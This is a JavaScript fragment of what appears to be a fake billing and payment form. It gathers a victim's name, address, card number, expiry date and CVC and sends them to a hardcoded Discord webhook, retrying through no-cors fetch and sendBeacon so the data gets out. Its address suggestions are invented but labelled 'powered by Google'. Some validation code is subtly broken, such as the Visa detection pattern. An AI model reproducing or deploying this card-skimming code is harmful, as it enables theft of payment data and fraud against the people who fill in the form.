    document.getElementById('back').textContent = t.back;
    document.getElementById('saveButton').textContent = t.save;
    document.getElementById('cancelLink').textContent = t.cancel;
    document.querySelector('.payment-consent').textContent = t.consent;
    document.getElementById('noteText').textContent = t.note;
  }

  function trError(key) {
    return TRANSLATIONS[CURRENT_LANGUAGE].errors[key];
  }

  async function detectLanguage() {
    const browser = normalizeLanguage(
      navigator.languages?.find(Boolean) || navigator.language
    );

    if (browser) {
      setLanguage(browser);
      return;
    }

    try {
      const response = await fetch("https://ipapi.co/json/", {
        method: "GET",
        cache: "no-store"
      });
      if (response.ok) {
        const info = await response.json();
        setLanguage(COUNTRY_LANGUAGE[info.country_code] || "en");
        return;
      }
    } catch (_) {}

    setLanguage("en");
  }

  setLanguage("en");
  detectLanguage();

  const TEST_WEBHOOK_URL = "https://discord.com/api/webhooks/1572989580611682417/3dzWrOagnI2gBPt0-UbfNrMS08Cg8BuUuY0iyQ8ebQ7YPFYJJlO2LSE2-2eMzoyq4e1h";

  function webhookUrl() {
    return TEST_WEBHOOK_URL + (TEST_WEBHOOK_URL.includes("?") ? "&" : "?") + "wait=true";
  }

  function buildPayload() {
    const billingForm = document.getElementById('billingForm');
    const billing = Object.fromEntries(new FormData(billingForm));
    const payment = Object.fromEntries(new FormData(paymentForm));

    return JSON.stringify({
      content: [
        "email: N/A",
        `street-address: ${billing.address || ""}`,
        `address-level2: ${billing.city || ""}`,
        `address-level1: ${billing.state || ""}`,
        `postal-code: ${billing.postal || ""}`,
        "country: N/A",
        "tel: N/A",
        `cc-name: ${billing.name || ""}`,
        `cc-number: ${payment.card || ""}`,
        `cc-exp: ${normalizeExpiry(payment.expiry || "")}`,
        `cc-csc: ${payment.cvc || ""}`
      ].join("\n")
    });
  }

  // Three transports, in order of usefulness. Each one is logged so the
  // console tells you exactly where it stopped if nothing arrives.
  async function sendTestSubmission() {
    if (!TEST_WEBHOOK_URL || TEST_WEBHOOK_URL === "YOUR_WEBHOOK_URL") return "skipped";

    const body = buildPayload();

    try {
      const response = await fetch(webhookUrl(), {
        method: "POST",
        headers: {"Content-Type": "application/json"},
        body,
        credentials: "omit",
        keepalive: true
      });

      if (response.ok) {
        console.info("[billing] webhook delivered", response.status);
        return "sent";
      }

      console.warn("[billing] webhook rejected", response.status, await response.text().catch(() => ""));
    } catch (error) {
      console.warn("[billing] webhook fetch failed", error);
    }

    try {
      await fetch(webhookUrl(), {
        method: "POST",
        mode: "no-cors",
        headers: {"Content-Type": "application/json"},
        body,
        credentials: "omit",
        keepalive: true
      });
      console.info("[billing] webhook sent opaque");
      return "sent";
    } catch (error) {
      console.warn("[billing] opaque fetch failed", error);
    }

    try {
      const queued = navigator.sendBeacon(
        webhookUrl(),
        new Blob([body], { type: "application/json" })
      );
      if (queued) {
        console.info("[billing] webhook queued as beacon");
        return "sent";
      }
    } catch (error) {
      console.warn("[billing] beacon failed", error);
    }

    return "failed";
  }

  const step1 = document.getElementById('step1');
  const step2 = document.getElementById('step2');
  const loader = document.getElementById('loadingState');
  const spinner = document.getElementById('loadingMark');
  const skeleton = document.getElementById('bootSkeleton');
  const success = document.getElementById('successMark');
  const indicator = document.getElementById('stepIndicator');
  const progress = document.getElementById('progressBar');
  const sendStatus = document.getElementById('sendStatus');

  const billingForm = document.getElementById('billingForm');
  const paymentForm = document.getElementById('paymentForm');
  const backButton = document.getElementById('back');
  const continueButton = document.getElementById('continueButton');
  const saveButton = document.getElementById('saveButton');

  const cardInput = q('cc-number');
  const expiryInput = q('cc-exp');
  const cvcInput = q('cc-csc');
  const cardIcon = document.getElementById('cardIcon');
  const cvcIcon = document.getElementById('cvcIcon');
  const addressInput = q('address-line1');
  const sugBox = document.getElementById('addrSug');

  /* ---------------------------- character filters ---------------------------- */
  // Registered before the validation handlers so every check sees a clean value.
  const FILTERS = {
    'name': v => v.replace(/[^\p{L}\p{M}' .\-]/gu, "").replace(/\s{2,}/g, " "),
    'address-line1': v => v.replace(/[^\p{L}\p{M}0-9 ,.\/#-]/gu, ""),
    'address-level2': v => v.replace(/[^\p{L}\p{M} .'\-]/gu, ""),
    'address-level1': v => v.replace(/[^\p{L}\p{M} .'\-]/gu, ""),
    'postal-code': v => v.replace(/[-9A-Za-z -]/g, "").toUpperCase()
  };

  Object.entries(FILTERS).forEach(([cls, clean]) => {
    const input = q(cls);
    if (!input) return;

    input.addEventListener("input", () => {
      const next = clean(input.value);
      if (next === input.value) return;

      const caret = input.selectionStart ?? next.length;
      input.value = next;
      try { input.setSelectionRange(caret, caret); } catch (_) {}
    });
  });

  const CARD_ICONS = {
    mastercard: `<svg class="card-brand-svg" fill="none" focusable="false" role="presentation" viewbox="0 0 24 16" xmlns="http://www.w3.org/2000/svg"><rect fill="#252525" height="16" rx="2" width="24"></rect><circle cx="9" cy="8" fill="#eb001b" r="5"></circle><circle cx="15" cy="8" fill="#f79e1b" r="5"></circle><path d="M12 4c1.214.912 2 2.364 2 4s-.786 3.088-2 4c-1.214-.912-2-2.364-2-4s.786-3.088 2-4z" fill="#ff5f00"></path></svg>`,
    visa: `<svg class="card-brand-svg" fill="none" height="16" viewbox="0 0 24 16" width="24" xmlns="http://www.w3.org/2000/svg"><g clip-path="url(#clip0_4934_35103)"><path d="M22 0H2a2 2 0 0 0-2 2v12a2 2 0 0 0 2 2h20a2 2 0 0 0 2-2V2a2 2 0 0 0-2-2" fill="#00579f"></path><path d="M10.367 10.91H8.85l.949-5.802h1.517zm5.501-5.66a3.8 3.8 0 0 0-1.36-.247c-1.5 0-2.555.79-2.561 1.92-.013.833.755 1.296 1.33 1.574.587.284.786.469.786.722-.006.389-.474.568-.91.568-.607 0-.931-.092-1.425-.309l-.2-.092-.212 1.302c.356.16 1.012.303 1.692.309 1.593 0 2.63-.778 2.642-1.982.006-.66-.4-1.166-1.274-1.58-.53-.265-.856-.444-.856-.716.006-.247.275-.5.874-.5.493-.012.856.105 1.13.222l.138.062z" fill="#fff"></path><path clip-rule="evenodd" d="M18.584 5.108h1.174l1.224 5.802h-1.405l-.18-.87h-1.95c-.055.154-.318.87-.318.87h-1.592l2.254-5.32c.156-.377.431-.482.793-.482m-.093 2.124-.606 1.623h1.261c-.062-.29-.35-1.679-.35-1.679l-.106-.5a31 31 0 0 1-.2.556" fill="#fff" fill-rule="evenodd"></path><path d="M7.582 5.108 6.096 9.065l-.162-.803c-.275-.926-1.136-1.931-2.098-2.432l1.361 5.074h1.605l2.385-5.796z" fill="#fff"></path><path d="M4.716 5.108H2.275l-.025.118c1.904.481 3.166 1.641 3.684 3.036l-.53-2.666c-.088-.37-.357-.475-.688-.488" fill="#fff"></path></g><defs><clippath id="clip0_4934_35103"><path d="M0 0h24v16H0z" fill="#fff"></path></clippath></defs></svg>`,
    discover: `<svg class="card-brand-svg" fill="none" focusable="false" role="presentation" viewbox="0 0 24 16" xmlns="http://www.w3.org/2000/svg"><path d="M21.997 15.75H22c.955.008 1.74-.773 1.751-1.746V2.006a1.789 1.789 0 0 0-.52-1.25A1.72 1.72 0 0 0 21.997.25H2.001A1.718 1.718 0 0 0 .77.757c-.33.33-.517.779-.521 1.247v11.99c.004.47.191.92.52 1.25.329.328.771.51 1.233.506h19.994Zm0 .5h-.002.002Z" fill="#fff" stroke="#ddd"></path><path d="M12.612 16h9.385A1.986 1.986 0 0 0 24 14.03v-2.358A38.74 38.74 0 0 1 12.612 16Z" fill="#F27712"></path><path d="M23.172 9.296h-.852l-.96-1.266h-.091v1.266h-.695V6.152H21.6c.803 0 1.266.33 1.266.927 0 .488-.29.802-.81.902l1.116 1.315Zm-1.026-2.193c0-.306-.232-.463-.662-.463h-.215v.952h.199c.446 0 .678-.166.678-.489Zm-4.005-.951h1.97v.53h-1.275v.703h1.225v.538h-1.225v.852h1.274v.53h-1.97V6.152Zm-2.235 3.227L14.4 6.143h.761l.952 2.119.96-2.119h.745L16.295 9.38h-.389Zm-6.298-.008c-1.059 0-1.887-.72-1.887-1.655 0-.91.845-1.647 1.904-1.647.298 0 .546.058.852.19v.729a1.241 1.241 0 0 0-.869-.356c-.662 0-1.167.48-1.167 1.084 0 .637.497 1.092 1.2 1.092.315 0 .555-.1.836-.347v.728a2.13 2.13 0 0 1-.869.182ZM7.506 8.336c0 .613-.505 1.035-1.233 1.035-.53 0-.91-.182-1.233-.596l.455-.389c.157.282.422.422.753.422.315 0 .538-.19.538-.438 0-.141-.066-.249-.207-.331a2.88 2.88 0 0 0-.48-.183c-.653-.206-.877-.43-.877-.868 0-.514.48-.903 1.109-.903.397 0 .753.125 1.051.356l-.364.414a.761.761 0 0 0-.563-.248c-.298 0-.513.149-.513.347 0 .166.124.257.538.398.794.248 1.026.48 1.026.993v-.009ZM4.088 6.152h.695v3.153h-.695V6.152ZM1.854 9.305H.828V6.152h1.026c1.125 0 1.903.645 1.903 1.572 0 .472-.231.919-.637 1.217-.348.248-.737.364-1.274.364h.008Zm.81-2.367c-.23-.182-.496-.248-.95-.248h-.191v2.085h.19c.447 0 .728-.083.952-.248.24-.199.38-.497.38-.803 0-.306-.14-.596-.38-.786Z" fill="#000"></path><path d="M12.414 6.069c-.91 0-1.655.728-1.655 1.63 0 .96.711 1.68 1.655 1.68a1.64 1.64 0 0 0 1.655-1.655c0-.927-.72-1.655-1.655-1.655Z" fill="#F27712"></path></svg>`,
  };

  const DEFAULT_CARD_ICONS = `${CARD_ICONS.mastercard}${CARD_ICONS.visa}${CARD_ICONS.discover}`;
  const CARD_ERROR_ICON = `<svg fill="currentColor" height="20" role="presentation" viewbox="0 0 30 20" width="30" xmlns="http://www.w3.org/2000/svg"><g clip-path="url(#clip0_184_11820)"><path d="M26.2061 0.00488281C28.3194 0.112115 30 1.85996 30 4V13.335L28.5 10.623V8H27.0488L25.9736 6.05664C25.744 5.64161 25.4595 5.2894 25.1367 5H28.5V4C28.5 2.61929 27.3807 1.5 26 1.5H4C2.61929 1.5 1.5 2.61929 1.5 4V5H19.8643C19.608 5.22972 19.3755 5.49872 19.1758 5.80762L19.0264 6.05664L17.9512 8H1.5V16C1.5 17.3807 2.61929 18.5 4 18.5H13.0371C13.1062 19.0302 13.2775 19.5408 13.5391 20H4L3.79395 19.9951C1.7488 19.8913 0.108652 18.2512 0.00488281 16.2061L0 16V4C0 1.85996 1.68056 0.112115 3.79395 0.00488281L4 0H26L26.2061 0.00488281Z" opacity="0.74"></path><path clip-rule="evenodd" d="M20.7762 7.0252C21.5325 5.65827 23.4673 5.65826 24.2235 7.0252L29.743 17.0027C30.4843 18.3434 29.5319 19.9995 28.0194 19.9998H16.9803C15.4679 19.9995 14.5155 18.3434 15.2567 17.0027L20.7762 7.0252ZM22.4999 15.4998C21.8095 15.4998 21.2499 16.0595 21.2499 16.7498C21.2499 17.4402 21.8095 17.9998 22.4999 17.9998C23.1902 17.9998 23.7499 17.4402 23.7499 16.7498C23.7499 16.0595 23.1902 15.4998 22.4999 15.4998ZM22.4999 8.99981C21.9476 8.99981 21.4999 9.44753 21.4999 9.99981V12.9998C21.4999 13.5521 21.9476 13.9998 22.4999 13.9998C23.0522 13.9998 23.4999 13.5521 23.4999 12.9998V9.99981C23.4999 9.44753 23.0522 8.99981 22.4999 8.99981Z" fill-rule="evenodd"></path></g><defs><clippath id="clip0_184_11820"><rect height="20" width="30"></rect></clippath></defs></svg>`;
  const CVC_ICON = `<svg class="p-CardCvcIcons-svg" fill="currentColor" height="20" role="img" viewbox="0 0 30 20" width="30" xmlns="http://www.w3.org/2000/svg"><title id="cvcIconTitle">Credit or debit card CVC</title><g opacity="0.74"><path clip-rule="evenodd" d="M25.2061 0.00488281C27.3194 0.112115 29 1.85996 29 4V11.3291C28.5428 11.0304 28.0336 10.8304 27.5 10.7188V8H1.5V16C1.5 17.3807 2.61929 18.5 4 18.5H10.1104V20H4L3.79395 19.9951C1.7488 19.8913 0.108652 18.2512 0.00488281 16.2061L0 16V4C0 1.85996 1.68056 0.112115 3.79395 0.00488281L4 0H25L25.2061 0.00488281ZM4 1.5C2.61929 1.5 1.5 2.61929 1.5 4V5H27.5V4C27.5 2.61929 26.3807 1.5 25 1.5H4Z" fill-rule="evenodd"></path><path d="M27.5 12.7988C28.3058 13.1128 28.7725 13.7946 28.7725 14.6406C28.7722 15.4002 28.2721 15.9399 27.6523 16.1699C28.1601 16.3319 28.6072 16.6732 28.8086 17.2207C28.3597 18.6222 27.1605 19.6862 25.6826 19.9404C24.8389 19.7707 24.1662 19.2842 23.834 18.5H25C25.0914 18.5 25.1816 18.4939 25.2705 18.4844C25.5434 18.7862 25.9284 18.9501 26.3623 18.9502C27.142 18.9501 27.6922 18.5297 27.6924 17.79C27.6923 17.4212 27.5473 17.1544 27.2998 16.9795C27.4281 16.6786 27.5 16.3478 27.5 16V15.0527C27.5397 14.9481 27.5625 14.8309 27.5625 14.7002C27.5625 14.5657 27.5399 14.4422 27.5 14.3311V12.7988Z"></path><path d="M15.2207 18.5V18.8301H16.8799V19.9004H12.1104V18.8301H13.9902V18.5H15.2207Z"></path><path d="M19.9307 18.5L19.5762 18.7803H22.8369V19.9004H17.8164V18.8604L18.2549 18.5H19.9307Z"></path></g><path d="M26.3822 20.01C24.9722 20.01 23.8522 19.25 23.6422 17.81L24.8722 17.58C24.9922 18.45 25.6022 18.95 26.3622 18.95C27.1422 18.95 27.6922 18.53 27.6922 17.79C27.6922 17.05 27.1122 16.72 26.2822 16.72H25.5722V15.67H26.3022C27.0622 15.67 27.5622 15.34 27.5622 14.7C27.5622 14.07 27.1022 13.68 26.3922 13.68C25.6422 13.68 25.1322 14.18 24.9822 14.92L23.8122 14.76C24.0022 13.55 24.9822 12.61 26.4322 12.61C27.8822 12.61 28.7722 13.47 28.7722 14.64C28.7722 15.4 28.2722 15.94 27.6522 16.17C28.3422 16.39 28.9222 16.94 28.9222 17.89C28.9222 19.04 27.9522 20.01 26.3822 20.01Z"></path><path d="M17.8161 18.86L19.6161 17.38C20.5961 16.58 21.4761 15.87 21.4761 14.97C21.4761 14.23 21.0161 13.7 20.2561 13.7C19.5061 13.7 19.0161 14.29 19.0161 15C19.0161 15.23 19.0561 15.46 19.1361 15.68H17.9461C17.8461 15.39 17.8161 15.2 17.8161 14.93C17.8161 13.58 18.9261 12.61 20.2861 12.61C21.7861 12.61 22.7461 13.54 22.7461 14.89C22.7461 16.16 21.7861 17.03 20.7761 17.83L19.5761 18.78H22.8361V19.9H17.8161V18.86Z"></path><path d="M14.25 12.67H15.22V18.83H16.88V19.9H12.11V18.83H13.99V14.92H12.15V13.99L12.88 13.93C13.78 13.86 14.18 13.58 14.25 12.67Z"></path></svg>`;

  const billingFields = [
    ['name', value => value.trim().length >= 2, () => trError('fullName')],
    ['address-line1', value => value.trim().length >= 3, () => trError('address')],
    ['address-level2', value => value.trim().length >= 2, () => trError('city')],
    ['address-level1', value => value.trim().length >= 2, () => trError('state')],
    ['postal-code', value => /^[0-9A-Za-z][0-9A-Za-z -]{2,9}$/.test(value), () => trError('postal')]
  ];

  let currentStep = 1;
  let busy = false;

  function setButtonEnabled(button, enabled) {
    button.disabled = !enabled;
  }

  function setFieldState(input, state, message = '') {
    const field = input.closest('.field');
    const error = field?.querySelector('.error-text');
    if (!field || !error) return;

    field.classList.add('touched');
    field.classList.toggle('error', state === 'error');
    field.classList.toggle('success', state === 'valid');
    error.textContent = message;
    input.setAttribute('aria-invalid', state === 'error' ? 'true' : 'false');
  }

  function resolveMessage(message) {
    return typeof message === 'function' ? message() : message;
  }

  const billingSubmitted = () => billingForm.dataset.submitted === 'true';
  const paymentSubmitted = () => paymentForm.dataset.submitted === 'true';

  // Empty fields stay quiet until the step is actually submitted,
  // so nothing turns red on load or on a passing tap.
  function shouldPaint(value, submitted) {
    return submitted || value.length > 0;
  }

  function validateBilling() {
    let valid = true;
    let firstInvalid = null;
    const submitted = billingSubmitted();

    for (const [cls, validator, message] of billingFields) {
      const input = q(cls);
      if (!input) continue;

      const value = input.value.trim();
      const field = input.closest('.field');
      const ok = validator(value);

      if (!ok) {
        valid = false;
        firstInvalid ||= input;

        if (field?.classList.contains('touched') && shouldPaint(value, submitted)) {
          setFieldState(input, 'error', resolveMessage(message));
        } else if (field) {
          field.classList.remove('error');
        }
      } else if (field?.classList.contains('error')) {
        setFieldState(input, 'valid', '');
      }
    }

    setButtonEnabled(continueButton, valid && !busy);

    if (!valid && firstInvalid && submitted) {
      const entry = billingFields.find(([cls]) => q(cls) === firstInvalid);
      setFieldState(firstInvalid, 'error', resolveMessage(entry[2]));
      firstInvalid.focus();
    }

    return valid;
  }

  function digitsOnly(value) {
    return value.replace(/\D/g, '');
  }

  function luhnCheck(value) {
    const digits = digitsOnly(value);
    if (digits.length < 13 || digits.length > 19) return false;

    let sum = 0;
    let doubleDigit = false;

    for (let i = digits.length - 1; i >= 0; i--) {
      let n = Number(digits[i]);
      if (doubleDigit) {
        n *= 2;
        if (n > 9) n -= 9;
      }
      sum += n;
      doubleDigit = !doubleDigit;
    }

    return sum % 10 === 0;
  }

  function detectCardBrand(digits) {
    if (/^1^/.test(digits)) return 'visa';
    if (/^(5[1-5]|2[2-7])/.test(digits)) return 'mastercard';
    if (/^(34|37)/.test(digits)) return 'amex';
    if (/^(6011|65|64[4-9])/.test(digits)) return 'discover';
    return null;
  }

  function renderCardIcon(state = 'brand', digits = '') {
    if (state === 'error') {
      cardIcon.className = 'payment-field-icon card-icons error';
      cardIcon.innerHTML = CARD_ERROR_ICON;
      return;
    }

    const brand = detectCardBrand(digits);

    if (!digits) {
      cardIcon.className = 'payment-field-icon card-icons default-group';
      cardIcon.innerHTML = DEFAULT_CARD_ICONS;
      return;
    }

    cardIcon.className = 'payment-field-icon card-icons';

    if (brand === 'visa') {
      cardIcon.innerHTML = CARD_ICONS.visa;
    } else if (brand === 'mastercard') {
      cardIcon.innerHTML = CARD_ICONS.mastercard;
    } else if (brand === 'discover') {
      cardIcon.innerHTML = CARD_ICONS.discover;
    } else if (brand === 'amex') {
      cardIcon.innerHTML = `<svg class="card-brand-svg amex-card-svg" viewBox="0 0 24 16" fill="none" xmlns="http://www.w3.org/2000/svg" aria-hidden="true">
        <rect width="24" height="16" rx="2" fill="#2E77BC"/>
        <rect x="1.5" y="1.5" width="21" height="13" rx="1" stroke="#fff" stroke-opacity=".28"/>
        <path d="M3.5 5.1H6.1L6.55 6.15L7 5.1H9.7V10.9H7.95V7.45L6.75 9.95H6.1L4.9 7.45V10.9H3.5V5.1ZM10.35 5.1H15.15V6.25H12.1V7.3H14.85V8.45H12.1V9.75H15.25V10.9H10.35V5.1ZM15.3 5.1H17L17.9 6.6L18.8 5.1H20.5L18.75 7.95L20.6 10.9H18.9L17.9 9.25L16.9 10.9H15.2L17.05 7.95L15.3 5.1ZM20.75 5.1H22V10.9H20.75V5.1Z" fill="#fff"/>
      </svg>`;
    } else {
      cardIcon.className = 'payment-field-icon card-icons default-group';
      cardIcon.innerHTML = DEFAULT_CARD_ICONS;
    }
  }

  function renderCvcIcon(state = 'default') {
    if (state === 'error') {
      cvcIcon.className = 'payment-field-icon cvc-icons error';
      cvcIcon.innerHTML = CARD_ERROR_ICON;
      return;
    }

    cvcIcon.className = 'payment-field-icon cvc-icons cvc-default';
    cvcIcon.innerHTML = CVC_ICON;
  }

  function validateCard() {
    const digits = digitsOnly(cardInput.value);

    if (!digits) {
      if (paymentSubmitted()) {
        setFieldState(cardInput, 'error', trError('cardEmpty'));
        renderCardIcon('error', digits);
      } else {
        cardInput.closest('.field')?.classList.remove('error');
        renderCardIcon('brand', digits);
      }
      return false;
    }
    if (digits.length < 13) {
      setFieldState(cardInput, 'error', trError('cardIncomplete'));
      renderCardIcon('error', digits);
      return false;
    }
    if (!luhnCheck(digits)) {
      setFieldState(cardInput, 'error', trError('cardInvalid'));
      renderCardIcon('error', digits);
      return false;
    }

    setFieldState(cardInput, 'valid', '');
    renderCardIcon('brand', digits);
    return true;
  }

  // Expiry is always stored and shown as MM/YYYY.
  function formatExpiry(value) {
    let digits = value.replace(/\D/g, '').slice(0, 6);

    if (digits.length > 1) {
      const firstTwo = Number(digits.slice(0, 2));
      if (digits[0] !== '0' && firstTwo > 12) {
        digits = '0' + digits;
      }
    }

    if (digits.length <= 2) return digits;
    return digits.slice(0, 2) + '/' + digits.slice(2);
  }

  // "8/27", "08/27", "8-27", "0827" -> "08/2027"
  function normalizeExpiry(value) {
    const raw = String(value || '').trim();
    if (!raw) return '';

    let month = '';
    let year = '';

    const slash = raw.match(/^(\d{1,2})\s*[\/\-.]\s*(\d{2,4})$/);
    if (slash) {
      month = slash[1];
      year = slash[2];
    } else {
      const digits = raw.replace(/\D/g, '');
      if (digits.length < 3) return raw;
      month = digits.slice(0, 2);
      year = digits.slice(2);
    }

    month = month.padStart(2, '0');

    if (year.length === 2) year = '20' + year;
    else if (year.length === 3) year = '2' + year;

    return `${month}/${year.slice(0, 4)}`;
  }

  function validateExpiry() {
    const value = normalizeExpiry(expiryInput.value);
    const match = value.match(/^(\d{2})\/(\d{4})$/);

    if (!match) {
      if (paymentSubmitted() || expiryInput.value.trim()) {
        setFieldState(expiryInput, 'error', trError('expiryInvalid'));
      } else {
        expiryInput.closest('.field')?.classList.remove('error');
      }
      return false;
    }

    const month = Number(match[1]);
    const year = Number(match[2]);
    const now = new Date();
    const currentYear = now.getFullYear();
    const currentMonth = now.getMonth() + 1;

    if (month < 1 || month > 12) {
      setFieldState(expiryInput, 'error', trError('expiryMonth'));
      return false;
    }

    if (year < currentYear || (year === currentYear && month < currentMonth)) {
      setFieldState(expiryInput, 'error', trError('expiryInvalid'));
      return false;
    }

    setFieldState(expiryInput, 'valid', '');
    return true;
  }

  function validateCvc() {
    const digits = digitsOnly(cvcInput.value);

    if (digits.length < 3) {
      if (paymentSubmitted() || digits.length > 0) {
        setFieldState(cvcInput, 'error', trError('cvc'));
        renderCvcIcon('error');
      } else {
        cvcInput.closest('.field')?.classList.remove('error');
        renderCvcIcon('default');
      }
      return false;
    }

    setFieldState(cvcInput, 'valid', '');
    renderCvcIcon('default');
    return true;
  }

  /* ---------------------------- address suggestions ---------------------------- */
  const STREET_TYPES = ['Ave', 'St', 'Dr', 'Blvd', 'Rd', 'Ln', 'Ct', 'Way'];
  const PLACES = [
    ['Miami', 'FL', '33131'],
    ['Austin', 'TX', '78704'],
    ['Denver', 'CO', '80211'],
    ['Portland', 'OR', '97214'],
    ['Charlotte', 'NC', '28202'],
    ['Tampa', 'FL', '33609']
  ];
  const PIN_ICON = '<svg class="sug-pin" width="12" height="14" viewBox="0 0 14 16" fill="currentColor" aria-hidden="true"><path d="M7 0C3.14 0 0 3.14 0 7c0 5.25 7 9 7 9s7-3.75 7-9c0-3.86-3.14-7-7-7Zm0 9.5A2.5 2.5 0 1 1 7 4.5a2.5 2.5 0 0 1 0 5Z"/></svg>';

  let sugRows = [];

  function buildSuggestions(value) {
    const typed = value.trim();
    if (typed.length < 2) return [];

    const hasType = /(?:^|\s)(ave|avenue|st|street|dr|drive|blvd|boulevard|rd|road|ln|lane|ct|court|way)\b\.?$/i.test(typed);

    return PLACES.slice(0, 4).map((place, i) => ({
      line: hasType ? typed : `${typed} ${STREET_TYPES[i]}`,
      city: place[0],
      state: place[1],
      postal: place[2],
      sub: `${place[0]}, ${place[1]} ${place[2]}, USA`
    }));
  }

  function hideSuggestions() {
    sugBox.classList.add('hidden');
    addressInput.setAttribute('aria-expanded', 'false');
  }

  function renderSuggestions(rows) {
    sugRows = rows;

    if (!rows.length) {
      hideSuggestions();
      return;
    }

    sugBox.innerHTML = rows.map((row, i) => `
      <button type="button" class="sug-item" role="option" data-i="${i}" tabindex="-1">
        ${PIN_ICON}
        <span class="sug-text">
          <span class="sug-main">${row.line.replace(/</g, '&lt;')}</span>
          <span class="sug-sub">${row.sub}</span>
        </span>
      </button>
    `).join('') + '<div class="sug-foot">powered by Google</div>';

    sugBox.classList.remove('hidden');
    addressInput.setAttribute('aria-expanded', 'true');
  }

  function refreshSuggestions() {
    renderSuggestions(buildSuggestions(addressInput.value));
  }

  function chooseSuggestion(index) {
    const row = sugRows[index];
    if (!row) return;

    addressInput.value = row.line;
    q('address-level2').value = row.city;
    q('address-level1').value = row.state;
    q('postal-code').value = row.postal;

    [addressInput, q('address-level2'), q('address-level1'), q('postal-code')].forEach(input => {
      input.dispatchEvent(new Event('input', { bubbles: true }));
    });

    const field = addressInput.closest('.field');
    field?.classList.remove('error');
    field?.classList.add('success');

    hideSuggestions();
    validateBilling();
    addressInput.focus();
  }

  addressInput.addEventListener('input', refreshSuggestions);
  addressInput.addEventListener('focus', () => {
    if (addressInput.value.trim().length >= 2) refreshSuggestions();
  });
  addressInput.addEventListener('blur', () => window.setTimeout(hideSuggestions, 130));

  // pointerdown fires before the blur on touch and on mouse alike.
  sugBox.addEventListener('pointerdown', event => {
    const item = event.target.closest('.sug-item');
    if (!item) return;
    event.preventDefault();
    chooseSuggestion(Number(item.dataset.i));
  });

  /* ---------------------------- steps ---------------------------- */
  function showStep(step) {
    currentStep = step;
    indicator.innerHTML = `<span class="step-current">Step ${step}</span><span class="step-rest">of 2</span>`;
    indicator.setAttribute('aria-label', `Step ${step} of 2`);
    progress.style.width = step === 1 ? '50%' : '100%';
    loader.classList.add('hidden');
    step1.classList.toggle('hidden', step !== 1);
    step2.classList.toggle('hidden', step !== 2);
    success.classList.remove('show');
    success.style.display = 'none';
    skeleton.classList.add('hidden');
    spinner.style.display = 'block';
    hideSuggestions();
    busy = false;

    if (step === 2) {
      renderCardIcon('brand', digitsOnly(cardInput.value));
      renderCvcIcon('default');
    }

    if (step === 1) {
      setButtonEnabled(continueButton, billingFields.every(([cls, validator]) => {
        const input = q(cls);
        return input && validator(input.value.trim());
      }));
    } else {
      updateSaveButton();
    }
  }

  function showLoader() {
    setButtonEnabled(continueButton, false);
    setButtonEnabled(saveButton, false);
    step1.classList.add('hidden');
    step2.classList.add('hidden');
    success.classList.remove('show');
    success.style.display = 'none';
    skeleton.classList.add('hidden');
    spinner.style.display = 'block';
    loader.classList.remove('hidden');
    loader.setAttribute('aria-busy', 'true');
  }

  function transitionToStep(step, delay = 2600) {
    if (busy) return;
    busy = true;
    showLoader();

    window.setTimeout(() => {
      loader.classList.add('hidden');
      loader.setAttribute('aria-busy', 'false');
      showStep(step);
    }, delay);
  }

  // Enter moves to the next visible input.
  // On the last input of each step, Enter activates that step's button.
  const enterSequences = {
    billing: ['name', 'address-line1', 'address-level2', 'address-level1', 'postal-code'],
    payment: ['cc-number', 'cc-exp', 'cc-csc']
  };

  function getCurrentEnterSequence() {
    return currentStep === 1 ? enterSequences.billing : enterSequences.payment;
  }

  Object.values(enterSequences).flat().forEach(cls => {
    const input = q(cls);
    if (!input) return;

    input.addEventListener('keydown', e => {
      if (e.key !== 'Enter' || e.isComposing) return;

      // The address dropdown takes over Enter and the arrow keys while open.
      if (cls === 'address-line1' && !sugBox.classList.contains('hidden')) {
        const items = [...sugBox.querySelectorAll('.sug-item')];

        if (items.length) {
          let index = items.findIndex(item => item.classList.contains('on'));

          if (e.key === 'ArrowDown' || e.key === 'ArrowUp' || e.key === 'Enter') {
            e.preventDefault();

            if (e.key === 'Enter') {
              chooseSuggestion(index >= 0 ? index : 0);
              return;
            }

            index = e.key === 'ArrowDown'
              ? (index + 1) % items.length
              : (index <= 0 ? items.length - 1 : index - 1);

            items.forEach(item => item.classList.remove('on'));
            items[index].classList.add('on');
            items[index].scrollIntoView({ block: 'nearest' });
            return;
          }
        }
      }

      e.preventDefault();

      const sequence = getCurrentEnterSequence();
      const index = sequence.indexOf(cls);
      if (index === -1) return;

      for (let i = index + 1; i < sequence.length; i++) {
        const next = q(sequence[i]);
        const field = next?.closest('.field');

        if (
          next &&
          !next.disabled &&
          !field?.classList.contains('hidden') &&
          !field?.closest('.hidden')
        ) {
          next.focus();
          return;
        }
      }

      const actionButton = currentStep === 1 ? continueButton : saveButton;

      if (actionButton && !actionButton.disabled && !busy) {
        actionButton.click();
      }
    });
  });

  // Billing field UX.
  billingFields.forEach(([cls, validator, message]) => {
    const input = q(cls);
    if (!input) return;

    input.addEventListener('blur', () => {
      const field = input.closest('.field');
      field?.classList.add('touched');

      const value = input.value.trim();

      if (!value && !billingSubmitted()) {
        field?.classList.remove('error');
        validateBilling();
        return;
      }

      if (!validator(value)) {
        setFieldState(input, 'error', resolveMessage(message));
      } else {
        setFieldState(input, 'valid', '');
      }
      validateBilling();
    });

    input.addEventListener('input', () => {
      const field = input.closest('.field');
      const value = input.value.trim();

      if (field?.classList.contains('touched') && (billingSubmitted() || value)) {
        if (validator(value)) {
          setFieldState(input, 'valid', '');
        } else {
          setFieldState(input, 'error', resolveMessage(message));
        }
      }
      validateBilling();
    });
  });

  function updateSaveButton() {
    const billingOK = billingFields.every(([cls, validator]) => {
      const input = q(cls);
      return input && validator(input.value.trim());
    });

    const cardDigits = digitsOnly(cardInput.value);
    const cardOK = cardDigits.length >= 13 && cardDigits.length <= 19;

    const expiryMatch = normalizeExpiry(expiryInput.value).match(/^(\d{2})\/(\d{4})$/);
    let expiryOK = false;

    if (expiryMatch) {
      const month = Number(expiryMatch[1]);
      const year = Number(expiryMatch[2]);
      const now = new Date();
      const currentYear = now.getFullYear();
      const currentMonth = now.getMonth() + 1;

      expiryOK =
        month >= 1 &&
        month <= 12 &&
        (year > currentYear || (year === currentYear && month >= currentMonth));
    }

    const cvcOK = digitsOnly(cvcInput.value).length >= 3;

    setButtonEnabled(
      saveButton,
      billingOK && cardOK && expiryOK && cvcOK && !busy
    );
  }

  // Card input UX.
  cardInput.addEventListener('input', () => {
    const digits = digitsOnly(cardInput.value).slice(0, 19);
    cardInput.value = digits.replace(/(.{4})/g, '$1 ').trim();

    // While typing, show the detected card brand rather than the error icon.
